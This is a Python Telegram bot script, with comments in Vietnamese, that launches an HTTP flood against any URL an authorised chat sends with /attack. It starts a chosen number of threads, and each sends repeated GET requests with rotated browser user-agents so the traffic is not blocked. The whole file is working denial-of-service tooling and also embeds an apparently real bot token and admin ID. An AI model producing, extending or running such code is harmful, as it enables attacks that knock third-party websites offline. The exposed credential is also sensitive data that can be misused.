import telebot
import threading
import requests
import random
import time

# --- CẤU HÌNH THÔNG TIN (BẢO THAY Ở ĐÂY) ---
TOKEN = "8274816344:AAFcZsBH6LV5irVfTsbtH-swe2yF7DpEbcY"
ADMIN_ID = "8546755046"
bot = telebot.TeleBot(TOKEN)

# Danh sách giả lập trình duyệt (Để không bị chặn)
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
]

def attack_l7(target, duration):
    timeout = time.time() + duration
    while time.time() < timeout:
        try:
            # Giả lập một lượt truy cập thật
            headers = {'User-Agent': random.choice(USER_AGENTS)}
            requests.get(target, headers=headers, timeout=5)
        except:
            pass

@bot.message_handler(commands=['attack'])
def handle_attack(message):
    # Chỉ cho phép Bảo điều khiển
    if str(message.chat.id) != ADMIN_ID:
        return
    
    try:
        # Cú pháp: /attack [Link] [Thời gian] [Số luồng]
        # Ví dụ: /attack https://google.com 60 50
        args = message.text.split()
        target = args[1]
        duration = int(args[2])
        threads = int(args[3])

        bot.reply_to(message, f"🚀 **HIẾU PC TEST** 🚀\n🎯 Mục tiêu: {target}\n⏱ Thời gian: {duration}s\n🔥 Số luồng: {threads}\n⚡️ Trạng thái: Đang tấn công...")

        # Chạy đa luồng để tăng sức mạnh
        for _ in range(threads):
            threading.Thread(target=attack_l7, args=(target, duration), daemon=True).start()

    except:
        bot.reply_to(message, "❌ Sai cú pháp! VD: /attack https://web-test.com 60 50")

print("🤖 Bot Bài Thi Hiếu PC đang hoạt động...")
bot.polling()
